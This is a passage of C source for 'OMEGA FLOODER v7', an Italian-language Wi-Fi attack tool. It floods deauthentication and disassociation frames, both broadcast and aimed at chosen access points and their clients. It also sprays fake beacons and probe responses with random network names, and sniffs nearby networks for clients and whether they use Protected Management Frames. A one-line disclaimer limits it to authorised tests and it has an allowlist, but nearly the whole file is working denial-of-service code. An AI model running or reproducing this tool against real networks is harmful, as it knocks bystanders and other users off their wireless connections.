        fprintf(stderr, "\x1b[33m[w] thread %d: SO_SNDBUF: %s\x1b[0m\n",
                ctx->tid, strerror(errno));

    // Local frame buffer with pre-applied radiotap
    unsigned char bufs[FRAME_COUNT][512];
    int lens[FRAME_COUNT];
    for (int i = 0; i < FRAME_COUNT; i++) {
        lens[i] = frame_templates[i].len;
        memcpy(bufs[i], radiotap_buf, RADIOTAP_LEN);
        memcpy(bufs[i] + RADIOTAP_LEN,
               frame_templates[i].data + RADIOTAP_LEN,
               lens[i] - RADIOTAP_LEN);
    }

    const char *ssid_alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-";

    while (running) {
        while (g_hopping && running) usleep(500);
        if (!running) break;

        const unsigned char *mac = NULL;
        if (g_targeted) mac = g_target_bssid;
        else if (g_num_discovered > 0)
            mac = g_discovered_bssids[rand_r(&seed) % g_num_discovered];

        // Burst
        for (int b = 0; b < 10 && running; b++) {
            // Against a single target, drive the bidirectional broadcast +
            // per-client deauth/disassoc pass once per burst, then skip the
            // generic deauth/disassoc templates below to avoid duplicating them.
            if (g_targeted) blast_target(sock, ctx, g_target_bssid);

            for (int type = 0; type < FRAME_COUNT && running; type++) {
                if (g_targeted &&
                    (type == FRAME_DEAUTH || type == FRAME_DISASSOC))
                    continue;  // handled by blast_target()
                unsigned char buf[512];
                int pklen = lens[type];
                memcpy(buf, bufs[type], pklen);
                memcpy(buf, radiotap_buf, RADIOTAP_LEN);

                unsigned char *wlan = buf + RADIOTAP_LEN;
                unsigned char fc = wlan[0];

                // Beacon special handling
                if (fc == 0x80) {
                    // Random BSSID (locally administered)
                    for (int i = 0; i < 6; i++)
                        wlan[10 + i] = (unsigned char)(rand_r(&seed) & 0xFF);
                    wlan[10] = (wlan[10] & 0xFE) | 0x02;  // locally administered
                    memcpy(wlan + 16, wlan + 10, 6);

                    // Timestamp
                    unsigned long long ts = (unsigned long long)(now_ms() * 1024);
                    memcpy(wlan + 24, &ts, 8);

                    // SSID IE
                    int ssid_len = (rand_r(&seed) % 10) + 1;
                    int pos = 36;
                    wlan[pos++] = 0x00;  // SSID
                    wlan[pos++] = (unsigned char)ssid_len;
                    for (int c = 0; c < ssid_len; c++)
                        wlan[pos++] = ssid_alphabet[rand_r(&seed) % (sizeof(ssid_alphabet) - 1)];
                    // Supported rates
                    wlan[pos++] = 0x01; wlan[pos++] = 0x04;
                    wlan[pos++] = 0x02; wlan[pos++] = 0x04;
                    wlan[pos++] = 0x0b; wlan[pos++] = 0x16;
                    // DS Params
                    wlan[pos++] = 0x03; wlan[pos++] = 0x01;
                    wlan[pos++] = (unsigned char)g_current_chan;
                    // Country IE (optional, for chaos)
                    wlan[pos++] = 0x07; wlan[pos++] = 0x03;
                    wlan[pos++] = 'U'; wlan[pos++] = 'S';
                    wlan[pos++] = 0x04;

                    pklen = RADIOTAP_LEN + pos;
                }
                // Probe response: random BSSID + SSID
                else if (fc == 0x50) {
                    for (int i = 0; i < 6; i++)
                        wlan[10 + i] = (unsigned char)(rand_r(&seed) & 0xFF);
                    wlan[10] = (wlan[10] & 0xFE) | 0x02;
                    memcpy(wlan + 16, wlan + 10, 6);

                    int ssid_len = (rand_r(&seed) % 10) + 1;
                    int pos = 36;
                    wlan[pos++] = 0x00;
                    wlan[pos++] = (unsigned char)ssid_len;
                    for (int c = 0; c < ssid_len; c++)
                        wlan[pos++] = ssid_alphabet[rand_r(&seed) % (sizeof(ssid_alphabet) - 1)];
                    wlan[pos++] = 0x01; wlan[pos++] = 0x04;
                    wlan[pos++] = 0x02; wlan[pos++] = 0x04;
                    wlan[pos++] = 0x0b; wlan[pos++] = 0x16;
                    pklen = RADIOTAP_LEN + pos;
                }
                else if (mac) {
                    apply_target(buf, pklen, mac);
                }

                // Pad odd length
                if (pklen & 1) buf[pklen++] = 0x00;

                ctx->local_attempted++;
                ssize_t ret = send(sock, buf, pklen, 0);
                if (ret > 0) ctx->local_sent++;
                else ctx->local_errors++;
            }
        }
        usleep(800);
    }

    close(sock);
    return NULL;
}

// ======================== VERIFICATION THREAD ========================
static void *verification_thread(void *arg) {
    (void)arg;
    int v_sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (v_sock < 0) return NULL;

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = g_ifindex;
    sll.sll_protocol = htons(ETH_P_ALL);
    if (bind(v_sock, (struct sockaddr *)&sll, sizeof(sll)) < 0) {
        close(v_sock);
        return NULL;
    }

    int rcvbuf = 4 * 1024 * 1024;
    if (setsockopt(v_sock, SOL_SOCKET, SO_RCVBUF, &rcvbuf, sizeof(rcvbuf)) < 0)
        fprintf(stderr, "\x1b[33m[w] verify: SO_RCVBUF: %s\x1b[0m\n", strerror(errno));

    struct timeval tv;
    tv.tv_sec = 0;
    tv.tv_usec = 100000;
    // RCVTIMEO is required for the sampling loop to not block forever; warn loudly.
    if (setsockopt(v_sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv)) < 0)
        fprintf(stderr, "\x1b[33m[w] verify: SO_RCVTIMEO: %s\x1b[0m\n", strerror(errno));

    unsigned char buf[512];
    int consecutive_empty = 0;

    while (running) {
        int sniffed = 0;
        long long t_start = now_ms();

        // Sample for 250ms
        while (running && (now_ms() - t_start) < 250) {
            int len = recv(v_sock, buf, sizeof(buf), 0);
            if (len <= 0) continue;
            if (len < 30) continue;

            // We need to find the 802.11 frame — it follows radiotap
            // Radiotap header length is at bytes 2-3
            if (len < 4) continue;
            int rt_len = buf[2] | (buf[3] << 8);
            // rt_len == len would make wlan[0] read one byte past the data.
            if (rt_len < 8 || rt_len >= len) continue;

            unsigned char *wlan = buf + rt_len;
            if (wlan[0] == 0xc0 || wlan[0] == 0xa0 ||
                wlan[0] == 0xc4 || wlan[0] == 0xb4) {
                sniffed++;
            }

            // ---- Passive recon on every captured 802.11 frame ----
            int wlan_len = len - rt_len;
            if (wlan_len < 24) continue;  // need full 3-address mgmt/data header
            unsigned char fc0 = wlan[0];
            unsigned char ftype = (fc0 >> 2) & 0x3;   // 0=mgmt,1=ctrl,2=data
            const unsigned char *a1 = wlan + 4;
            const unsigned char *a2 = wlan + 10;
            const unsigned char *a3 = wlan + 16;

            int sig_dbm = 0;
            int have_sig = radiotap_signal_dbm(buf, len, &sig_dbm);

            pthread_mutex_lock(&g_intel_lock);

            // Beacon (0x80) / probe-response (0x50): BSSID is addr3. Learn it
            // passively (subject to the allowlist) so recon grows its BSSID set
            // beyond what nmcli reported, and parse RSN for PMF here.
            if (ftype == 0 && (fc0 == 0x80 || fc0 == 0x50)) {
                int bidx = intel_index_for(a3);
                if (bidx >= 0) {
                    if (have_sig) { g_intel[bidx].rssi_dbm = sig_dbm; g_intel[bidx].rssi_valid = 1; }
                    parse_beacon_rsn(bidx, wlan + 24, wlan_len - 24);
                    // Learn the target's channel passively from its DS-Param-Set
                    // so --lock-channel can lock the right channel even when the
                    // BSSID never showed up in the nmcli scan. Guarded by the
                    // intel lock (held here); main reads g_target_channel.
                    if (g_targeted && mac_equal(a3, g_target_bssid)) {
                        int beacon_chan = parse_beacon_channel(wlan + 24, wlan_len - 24);
                        if (beacon_chan > 0) g_target_channel = beacon_chan;
                    }
                }
            }

            // A frame is "for" a BSSID if any of its addresses matches a known
            // BSSID; the other non-broadcast, non-BSSID address is a client.
            const unsigned char *addrs[3] = { a1, a2, a3 };
            for (int ai = 0; ai < 3; ai++) {
                int idx = -1;
                // Only match against already-known BSSIDs for client learning.
                for (int k = 0; k < g_num_discovered; k++)
                    if (mac_equal(g_discovered_bssids[k], addrs[ai])) { idx = k; break; }
                if (idx < 0) continue;
                if (have_sig) { g_intel[idx].rssi_dbm = sig_dbm; g_intel[idx].rssi_valid = 1; }
                // The other two addresses: any non-broadcast, non-this-BSSID
                // unicast address is a candidate client of this BSSID.
                for (int aj = 0; aj < 3; aj++) {
                    if (aj == ai) continue;
                    const unsigned char *cand = addrs[aj];
                    if (mac_is_broadcast(cand)) continue;
                    if (cand[0] & 0x01) continue;             // skip multicast
                    if (mac_equal(cand, g_discovered_bssids[idx])) continue;
                    intel_add_client(idx, cand);
                }
                break;  // one BSSID match per frame is enough
            }
            pthread_mutex_unlock(&g_intel_lock);
        }

        if (sniffed > 0) {
            consecutive_empty = 0;
            g_verified_on_air += sniffed;
        } else {
            consecutive_empty++;
            if (consecutive_empty >= 4) {  // 1+ second with zero frames
                g_verification_fails++;
            }
        }
        usleep(50000);
    }

    close(v_sock);
    return NULL;
}

// ======================== INJECTION TEST ========================
static int run_injection_test(const char *ifname) {
    printf("\n\x1b[33m[*] TEST INJECTION — invio 200 deauth frame di prova...\x1b[0m\n");

    int sock = socket(AF_PACKET, SOCK_RAW, 0);
    if (sock < 0) die("test socket");

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = g_ifindex;
    sll.sll_protocol = 0;
    if (bind(sock, (struct sockaddr *)&sll, sizeof(sll)) < 0) { close(sock); die("test bind"); }

    int one = 1;
    if (setsockopt(sock, SOL_PACKET, PACKET_QDISC_BYPASS, &one, sizeof(one)) < 0)
        fprintf(stderr, "\x1b[33m[w] test: PACKET_QDISC_BYPASS: %s\x1b[0m\n", strerror(errno));

    unsigned char buf[128];
    memcpy(buf, radiotap_buf, RADIOTAP_LEN);
    memcpy(buf + RADIOTAP_LEN, frame_templates[FRAME_DEAUTH].data + RADIOTAP_LEN,
           frame_templates[FRAME_DEAUTH].len - RADIOTAP_LEN);
    int plen = frame_templates[FRAME_DEAUTH].len;
    if (g_targeted) apply_target(buf, plen, g_target_bssid);

    int success = 0, fail = 0;
    for (int i = 0; i < 200; i++) {
        ssize_t ret = send(sock, buf, plen, 0);
        if (ret > 0) success++;
        else fail++;
        usleep(1000);
    }
    close(sock);

    printf("  send() OK:  \x1b[32m%d\x1b[0m\n", success);
    printf("  send() ERR: \x1b[31m%d\x1b[0m\n", fail);

    // Launch tcpdump for 2 seconds
    printf("\x1b[33m[*] Verifica con tcpdump per 2 secondi...\x1b[0m\n");
    char cmd[256];
    snprintf(cmd, sizeof(cmd),
             "timeout 2 tcpdump -i %s -e -c 50 type mgt subtype deauth 2>/dev/null | wc -l",
             ifname);
    FILE *fp = popen(cmd, "r");
    int heard = 0;
    if (fp) {
        if (fscanf(fp, "%d", &heard) != 1) heard = 0;
        pclose(fp);
    }

    printf("\n\x1b[36m══════════════ TEST RISULTATI ══════════════\x1b[0m\n");
    printf("  send() OK:   %d\n", success);
    printf("  send() ERR:  %d\n", fail);
    printf("  Su aria:     %d (tcpdump 2s)\n", heard);
    printf("\x1b[36m══════════════════════════════════════════\x1b[0m\n");

    if (heard > 0) {
        printf("\x1b[32m[✓] INJECTION FUNZIONANTE — frame rilevati in aria!\x1b[0m\n");
        return 1;
    } else if (success > 0) {
        printf("\x1b[33m[?] send() OK ma nessun frame rilevato.\x1b[0m\n");
        printf("   Cause possibili:\n");
        printf("   • Radiotap header incompatibile con chipset\n");
        printf("   • Canale errato\n");
        printf("   • La scheda non supporta injection su questo canale\n");
        return 0;
    }
    printf("\x1b[31m[✗] INJECTION FALLITA — send() restituisce errore.\x1b[0m\n");
    return -1;
}

// ======================== DISPLAY ========================
static void *display_thread(void *arg) {
    (void)arg;
    unsigned long long prev_attempted = 0;
    unsigned long long prev_sent = 0;
    unsigned long long prev_verified = 0;
    long long last_time = now_ms();
    unsigned long long peak_pps = 0;
    char mb[22];

    while (running) {
        long long now = now_ms();
        if (now - last_time < 1000) {
            usleep(100000);
            continue;
        }

        unsigned long long d_attempt = g_total_attempted - prev_attempted;
        unsigned long long d_sent = g_total_sent - prev_sent;
        unsigned long long pps = d_sent;
        if (pps > peak_pps) { peak_pps = pps; g_peak_pps = peak_pps; }

        printf("\033[2J\033[H");
        printf("\x1b[36m\x1b[1m"
               "  ██████╗ ███╗   ███╗███████╗ ██████╗  █████╗ \n"
               " ██╔═══██╗████╗ ████║██╔════╝██╔════╝ ██╔══██╗\n"
               " ██║   ██║██╔████╔██║█████╗  ██║  ███╗███████║\n"
               " ██║   ██║██║╚██╔╝██║██╔══╝  ██║   ██║██╔══██║\n"
               " ╚██████╔╝██║ ╚═╝ ██║███████╗╚██████╔╝██║  ██║\n"
               "  ╚═════╝ ╚═╝     ╚═╝╚══════╝ ╚═════╝ ╚═╝  ╚═╝\n\x1b[0m"
               "\x1b[31m           OMEGA v7.0  —  By Marchy\x1b[0m\n");
        printf("\x1b[36m═══════════════════════════════════════════\x1b[0m\n");
        printf("  IF:    \x1b[33m%s\x1b[0m  | Driver: \x1b[33m%s\x1b[0m\n", g_ifname, g_driver_name);
        printf("  CH:    \x1b[33m%d\x1b[0m/%d  | Thr: \x1b[33m%d\x1b[0m  | Hold: %dms\n",
               g_current_chan, g_num_channels, g_num_threads, g_hold_ms);

        if (g_targeted) {
            mac_str(g_target_bssid, mb);
            printf("  Target:\x1b[35m %s\x1b[0m\n", mb);
        } else {
            printf("  Mode:  \x1b[36mBROADCAST\x1b[0m (%d BSSID scoperti)\n", g_num_discovered);
        }

        // ---- Per-BSSID recon intelligence (PMF / RSSI / clients) ----
        printf("\x1b[36m──────────────── RECON ────────────────────\x1b[0m\n");
        pthread_mutex_lock(&g_intel_lock);
        int shown = 0;
        for (int i = 0; i < g_num_discovered && shown < 6; i++) {
            // In targeted mode only show the target's intel.
            if (g_targeted && !mac_equal(g_discovered_bssids[i], g_target_bssid))
                continue;
            char bm[22];
            mac_str(g_discovered_bssids[i], bm);
            bssid_intel_t *it = &g_intel[i];
            char rssi[16];
            if (it->rssi_valid) snprintf(rssi, sizeof(rssi), "%ddBm", it->rssi_dbm);
            else                snprintf(rssi, sizeof(rssi), "  ?  ");
            const char *pmf;
            if (!it->rsn_seen)        pmf = "PMF:?";
            else if (it->pmf_required) pmf = "\x1b[31mPMF:REQUIRED\x1b[0m";
            else if (it->pmf_capable)  pmf = "\x1b[33mPMF:capable\x1b[0m";
            else                       pmf = "\x1b[32mPMF:no\x1b[0m";
            printf("  %s %6s %d cl %s\n", bm, rssi, it->num_clients, pmf);
            if (it->rsn_seen && it->pmf_required)
                printf("    \x1b[31m⚠ PMF richiesto -> deauth INEFFICACE su questo AP\x1b[0m\n");
            shown++;
        }
        if (shown == 0) printf("  (in attesa di beacon/frame...)\n");
        pthread_mutex_unlock(&g_intel_lock);

        printf("\x1b[36m───────────────────────────────────────────\x1b[0m\n");
        printf("  Tentati:  \x1b[37m%-12llu\x1b[0m  %-8llu/s\n", g_total_attempted, d_attempt);
        printf("  Inviati:  \x1b[32m%-12llu\x1b[0m  %-8llu/s\n", g_total_sent, d_sent);
        printf("  Falliti:  \x1b[31m%-12llu\x1b[0m  Peak: \x1b[35m%llu PPS\x1b[0m\n",
               g_total_errors, peak_pps);

        if (g_verify) {
            unsigned long long d_ver = g_verified_on_air - prev_verified;
            printf("  ↓ Aria:   \x1b[34m%-12llu\x1b[0m  (%d/s sample)\n",
                   g_verified_on_air, (int)d_ver);
            if (g_verification_fails > 0)
                printf("  ⚠ \x1b[31m%d verif. fallite\x1b[0m\n", (int)g_verification_fails);
        }

        printf("  CPU:   \x1b[31m%.1f°C\x1b[0m\n", get_cpu_temp());

        if (g_verify && g_verification_fails >= 5) {
            printf("\n\x1b[31m[✗] NESSUN FRAME RILEVATO IN ARIA per 5+ campionamenti!\x1b[0m\n");
            printf("\x1b[33m  Possibili cause:\x1b[0m\n");
            printf("  • Radiotap incompatibile col chipset (driver: %s)\n", g_driver_name);
            printf("  • Canale sbagliato per il target\n");
            printf("  • Usa --test per diagnosi approfondita\n");
        }

        printf("\x1b[36m═══════════════════════════════════════════\x1b[0m\n");
        printf("  CTRL+C x1: ferma  |  x2: forza\n");
        fflush(stdout);

        prev_attempted = g_total_attempted;
        prev_sent = g_total_sent;
        prev_verified = g_verified_on_air;
        last_time = now;
    }
    return NULL;
}

// ======================== USAGE ========================
static void usage(const char *prog) {
    printf(
"OMEGA FLOODER v7 — 802.11 management-frame injection / Wi-Fi recon tool\n"
"\n"
"Solo per test autorizzati su reti di tua proprieta'.\n"
"\n"
"Uso:\n"
"  sudo %s [interface] [options]\n"
"  sudo %s                      # modalita' interattiva\n"
"\n"
"Targeting / effectiveness:\n"
"  --bssid=AA:BB:CC:DD:EE:FF    BSSID target (broadcast se omesso)\n"
"  --lock-channel               Resta sul canale del BSSID target (no hopping)\n"
"  --allowlist=FILE             Limita discovery/target ai BSSID nel file\n"
"                               (un MAC per riga, '#' = commento)\n"
"\n"
"Tuning:\n"
"  --threads=N                  Thread worker (default 4, max %d)\n"
"  --hold=MS                    ms per canale prima dell'hop (default 1000)\n"
"  --channels=\"1 6 11\"          Canali da usare (default: scan automatico)\n"
"\n"
"Diagnostica:\n"
"  --test                       Test injection (200 frame + verify, no flood)\n"
"  --no-verify                  Disabilita verification/recon thread\n"
"  -h, --help                   Mostra questo aiuto ed esce\n"
"\n"
"Nota: il deauth/disassoc e' INEFFICACE contro AP con PMF/802.11w (WPA3 o\n"
"WPA2 con Protected Management Frames richiesti). Il tool segnala 'PMF:\n"
"required' quando rileva questa condizione tramite l'IE RSN nei beacon.\n",
        prog, prog, MAX_THREADS);
}

// Structured single-line log helper (level + key=value style) for the logfile.
static void logline(const char *level, const char *fmt, ...) {
    if (!g_log) return;
    char msg[512];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(msg, sizeof(msg), fmt, ap);
    va_end(ap);
    fprintf(g_log, "ts=%lld level=%s %s\n", now_ms(), level, msg);
    fflush(g_log);
}

// ======================== CLEANUP / SIGNAL ========================
static char g_saved_reg[8] = "";   // regulatory domain to restore at exit
static int  g_cleanup_armed = 0;   // only run cleanup once, after monitor mode

// atexit handler: restore managed mode, restart NetworkManager/wpa_supplicant
// and restore the previous regulatory domain. Idempotent-ish via a guard flag.
static void cleanup_atexit(void) {
    if (!g_cleanup_armed) return;
    g_cleanup_armed = 0;
    if (g_ifname[0]) {
        set_monitor_mode(g_ifname, 0);  // back to managed + restart NM
        safe_cmd("systemctl start wpa_supplicant 2>/dev/null");
    }
    if (g_saved_reg[0])
        safe_cmd("iw reg set %s 2>/dev/null", g_saved_reg);
}

// Async-signal-safe: only touch sig_atomic_t flags here. All cleanup, printing
// and (on a 2nd Ctrl+C) the forced exit happen in the main thread run loop /
// atexit handler.
static void signal_handler(int sig) {
    (void)sig;
    g_sigint_count++;
    running = 0;
    if (g_sigint_count >= 2) {
        // _exit() is async-signal-safe; force-quit immediately without cleanup.
        _exit(1);
    }
}

// Save the current regulatory domain (the 2-letter country) so we can restore it
// instead of leaving the card pinned to a hardcoded domain. Best-effort.
static void save_reg_domain(void) {
    FILE *fp = popen("iw reg get 2>/dev/null | awk '/country/{print $2; exit}'", "r");
    if (!fp) return;
    char buf[16];
    if (fgets(buf, sizeof(buf), fp)) {
        // Format is like "US:" — keep the leading letters only.
        int j = 0;
        for (int i = 0; buf[i] && j < (int)sizeof(g_saved_reg) - 1; i++) {
            if (isalpha((unsigned char)buf[i])) g_saved_reg[j++] = buf[i];
            else break;
        }
        g_saved_reg[j] = '\0';
    }
    pclose(fp);
}

// Read g_target_channel under the intel lock. The sniffer thread writes it
// (passive DS-Param-Set learning) while holding g_intel_lock, so reads must take
// the same lock to observe a consistent value. Returns the channel or 0.
static int read_target_channel(void) {
    pthread_mutex_lock(&g_intel_lock);
    int ch = g_target_channel;
    pthread_mutex_unlock(&g_intel_lock);
    return ch;
}

// ======================== MAIN ========================
int main(int argc, char *argv[]) {
    // --help/-h works without root so users can read usage freely.
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage(argv[0]);
            return 0;
        }
    }

    if (getuid() != 0) {
        fprintf(stderr, "\x1b[31m[!] SERVE ROOT.\x1b[0m\n");
        return 1;
    }

    int test_only = 0;
    g_num_threads = 4;
    g_hold_ms = 1000;
    char *bssid_str = NULL;
    const char *allowlist_path = NULL;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--test") == 0) test_only = 1;
        else if (strcmp(argv[i], "--no-verify") == 0) g_verify = 0;
        else if (strcmp(argv[i], "--lock-channel") == 0) g_lock_channel = 1;
        else if (strncmp(argv[i], "--allowlist=", 12) == 0) allowlist_path = argv[i] + 12;
        else if (strncmp(argv[i], "--bssid=", 8) == 0) bssid_str = argv[i] + 8;
        else if (strncmp(argv[i], "--threads=", 10) == 0) g_num_threads = atoi(argv[i] + 10);
        else if (strncmp(argv[i], "--hold=", 7) == 0) g_hold_ms = atoi(argv[i] + 7);
        else if (strncmp(argv[i], "--channels=", 11) == 0) {
            char *tok = strtok(argv[i] + 11, " ,");
            int tc = 0;
            while (tok && tc < MAX_CHANNELS) {
                int c = atoi(tok);
                if (c > 0) g_channels[tc++] = c;
                tok = strtok(NULL, " ,");
            }
            if (tc > 0) g_num_channels = tc;
        }
        else if (argv[i][0] != '-') {
            if (!g_ifname[0]) {
                validate_ifname(argv[i]);  // reject before it can reach system()
                strncpy(g_ifname, argv[i], IFNAMSIZ - 1);
                g_ifname[IFNAMSIZ - 1] = '\0';
            }
            else if (!bssid_str && strchr(argv[i], ':')) bssid_str = argv[i];
        }
    }

    if (allowlist_path) load_allowlist(allowlist_path);

    printf("\033[2J\033[H");
    printf("\x1b[36m\x1b[1m"
           "  ██████╗ ███╗   ███╗███████╗ ██████╗  █████╗ \n"
           " ██╔═══██╗████╗ ████║██╔════╝██╔════╝ ██╔══██╗\n"
           " ██║   ██║██╔████╔██║█████╗  ██║  ███╗███████║\n"
           " ██║   ██║██║╚██╔╝██║██╔══╝  ██║   ██║██╔══██║\n"
           " ╚██████╔╝██║ ╚═╝ ██║███████╗╚██████╔╝██║  ██║\n"
           "  ╚═════╝ ╚═╝     ╚═╝╚══════╝ ╚═════╝ ╚═╝  ╚═╝\n\x1b[0m"
           "\x1b[31m           OMEGA v7.0  —  By Marchy\x1b[0m\n\n");

    // --- Interface ---
    if (!g_ifname[0]) {
        printf("\x1b[36m[*] Interfacce:\x1b[0m\n");
        FILE *fp = popen("iw dev 2>/dev/null | grep Interface | awk '{print $2}'", "r");
        if (!fp) die("iw dev");
        char list[10][IFNAMSIZ];
        int count = 0;
        while (fgets(list[count], IFNAMSIZ, fp) && count < 10) {
            list[count][strcspn(list[count], "\n")] = 0;
            printf("  \x1b[33m[%d]\x1b[0m %s\n", count + 1, list[count]);
            count++;
        }
        pclose(fp);
        if (count == 0) die("Nessuna interfaccia wireless");
        printf("\x1b[33m[?] Scegli (1-%d): \x1b[0m", count);
        int ch;
        if (scanf("%d", &ch) != 1) { fprintf(stderr, "\x1b[31m[!] Input non valido.\x1b[0m\n"); return 1; }
        getchar();
        if (ch < 1 || ch > count) return 1;
        validate_ifname(list[ch - 1]);  // defensive: names come from `iw dev`
        strncpy(g_ifname, list[ch - 1], IFNAMSIZ - 1);
        g_ifname[IFNAMSIZ - 1] = '\0';

        char buf[64];
        printf("\x1b[33m[?] Threads (default %d): \x1b[0m", g_num_threads);
        if (fgets(buf, sizeof(buf), stdin) && buf[0] != '\n') {
            int t = atoi(buf); if (t > 0 && t <= MAX_THREADS) g_num_threads = t;
        }

        printf("\x1b[33m[?] Canali (invio=auto, es: 1 6 11): \x1b[0m");
        if (fgets(buf, sizeof(buf), stdin) && buf[0] != '\n') {
            char *tok = strtok(buf, " ,\n");
            int tc = 0;
            while (tok && tc < MAX_CHANNELS) { int c = atoi(tok); if (c > 0) g_channels[tc++] = c; tok = strtok(NULL, " ,\n"); }
            if (tc > 0) { g_num_channels = tc; printf("\x1b[32m[+] Canali: "); for(int i=0;i<tc;i++) printf("%d ", g_channels[i]); printf("\x1b[0m\n"); }
        }

        printf("\x1b[33m[?] BSSID target (invio=broadcast): \x1b[0m");
        if (fgets(buf, sizeof(buf), stdin)) {
            buf[strcspn(buf, "\n")] = 0;
            if (strlen(buf) > 10 && strchr(buf, ':')) bssid_str = strdup(buf);
        }
    }

    if (!iface_exists(g_ifname)) die("Interfaccia non trovata");

    if (bssid_str) {
        if (parse_mac(bssid_str, g_target_bssid)) {
            if (!allowlist_permits(g_target_bssid)) {
                fprintf(stderr,
                    "\x1b[31m[!] BSSID target '%s' non e' nell'allowlist — rifiutato.\x1b[0m\n",
                    bssid_str);
                return 1;
            }
            g_targeted = 1;
            // Seed the target into the discovered list so recon (clients/PMF/
            // RSSI) can attach intel to it immediately.
            memcpy(g_discovered_bssids[0], g_target_bssid, 6);
            memset(&g_intel[0], 0, sizeof(g_intel[0]));
            g_num_discovered = 1;
        } else {
            fprintf(stderr, "\x1b[33m[w] BSSID '%s' non valido, uso broadcast\x1b[0m\n", bssid_str);
        }
    }

    const char *driver = detect_driver(g_ifname);
    snprintf(g_driver_name, sizeof(g_driver_name), "%.*s",
             (int)sizeof(g_driver_name) - 1, driver);
    init_radiotap(driver);
    build_frames();

    int tmp_sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (tmp_sock < 0) die("socket");
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    snprintf(ifr.ifr_name, IFNAMSIZ, "%s", g_ifname);
    if (ioctl(tmp_sock, SIOCGIFINDEX, &ifr) < 0) die("ifindex");
    g_ifindex = ifr.ifr_ifindex;
    close(tmp_sock);

    // Save the current regulatory domain so we can restore it on exit instead
    // of leaving the card pinned to whatever we set below.
    save_reg_domain();
    // Register cleanup so managed mode/NM/reg-domain are restored on any normal
    // exit path (not just the happy path at the end of main).
    atexit(cleanup_atexit);

    printf("\x1b[33m[*] Fermo NetworkManager/wpa_supplicant...\x1b[0m\n");
    safe_cmd("systemctl stop NetworkManager wpa_supplicant 2>/dev/null");

    printf("\x1b[33m[*] Monitor mode su %s...\x1b[0m\n", g_ifname);
    set_monitor_mode(g_ifname, 1);
    g_cleanup_armed = 1;  // from here on, cleanup must run
    safe_cmd("iw dev %s set power_save off 2>/dev/null", g_ifname);

    if (g_num_channels == 0) {
        printf("\x1b[36m[*] Scansione canali...\x1b[0m\n");
        discover_bssids();
        printf("\x1b[32m[+] %d BSSID su %d canali\x1b[0m\n", g_num_discovered, g_num_channels);
    }

    if (g_targeted) { char mb2[22]; mac_str(g_target_bssid, mb2); printf("\x1b[35m[!] TARGET: %s\x1b[0m\n", mb2); }

    printf("\x1b[36m[*] Threads: %d  |  Hold: %dms  |  Canali: %d  |  Driver: %s\x1b[0m\n",
           g_num_threads, g_hold_ms, g_num_channels, g_driver_name);

    if (test_only) {
        int r = run_injection_test(g_ifname);
        cleanup_atexit();  // restore managed mode / NM / reg-domain
        return r >= 0 ? 0 : 1;
    }

    // sigaction over signal(): explicit, portable disposition with no SA_RESTART
    // surprises. SA_RESTART keeps blocking syscalls usable across the handler.
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = signal_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = SA_RESTART;
    if (sigaction(SIGINT, &sa, NULL) < 0)
        fprintf(stderr, "\x1b[33m[w] sigaction(SIGINT): %s\x1b[0m\n", strerror(errno));
    if (sigaction(SIGTERM, &sa, NULL) < 0)
        fprintf(stderr, "\x1b[33m[w] sigaction(SIGTERM): %s\x1b[0m\n", strerror(errno));

    // Best-effort realtime tuning: warn (non-fatal) if the kernel refuses.
    struct sched_param sp;
    sp.sched_priority = sched_get_priority_max(SCHED_FIFO);
    if (sched_setscheduler(0, SCHED_FIFO, &sp) < 0)
        fprintf(stderr, "\x1b[33m[w] sched_setscheduler(SCHED_FIFO): %s\x1b[0m\n", strerror(errno));
    if (setpriority(PRIO_PROCESS, 0, -20) < 0)
        fprintf(stderr, "\x1b[33m[w] setpriority(-20): %s\x1b[0m\n", strerror(errno));
    if (mlockall(MCL_CURRENT | MCL_FUTURE) < 0)
        fprintf(stderr, "\x1b[33m[w] mlockall: %s\x1b[0m\n", strerror(errno));

    g_log = fopen("omega_flooder.log", "a");
    if (g_log) {
        logline("info",
                "event=start if=%s driver=%s threads=%d target=%s hold_ms=%d lock=%d allowlist=%d",
                g_ifname, g_driver_name, g_num_threads,
                g_targeted ? "specific" : "broadcast", g_hold_ms,
                g_lock_channel, g_allowlist_active);
    }

    pthread_t vthread;
    if (g_verify) pthread_create(&vthread, NULL, verification_thread, NULL);

    pthread_t dthread;
    pthread_create(&dthread, NULL, display_thread, NULL);

    pthread_t threads[MAX_THREADS];
    thread_ctx_t ctxs[MAX_THREADS];
    int n = (g_num_threads > MAX_THREADS) ? MAX_THREADS : g_num_threads;
    for (int t = 0; t < n; t++) {
        ctxs[t].tid = t;
        ctxs[t].local_attempted = 0;
        ctxs[t].local_sent = 0;
        ctxs[t].local_errors = 0;
        pthread_create(&threads[t], NULL, flood_thread, &ctxs[t]);
    }

    // Channel lock: with a single target, --lock-channel stops hopping and
    // stays on the target's channel for maximum useful pps. Hopping remains the
    // default whenever there is no single target.
    //
    // We must lock onto the *target's* channel, never g_channels[0]: locking the
    // wrong channel makes every injected frame miss the target — the opposite of
    // the intended effect. The channel may already be known (nmcli scan), but if
    // not, give the verification/recon thread a short window to learn it
    // passively from the target's beacon DS-Param-Set. If it still can't be
    // resolved, refuse to lock and keep hopping (loudly warned).
    int locked = (g_lock_channel && g_targeted);
    int lock_chan = 0;
    if (locked) {
        if (read_target_channel() == 0 && g_verify) {
            printf("\x1b[33m[*] Canale target sconosciuto: attendo un beacon "
                   "(max 5s) per il lock...\x1b[0m\n");
            for (int w = 0; w < 50 && running && read_target_channel() == 0; w++)
                usleep(100000);  // 100ms * 50 = 5s
        }
        lock_chan = read_target_channel();
        if (lock_chan > 0) {
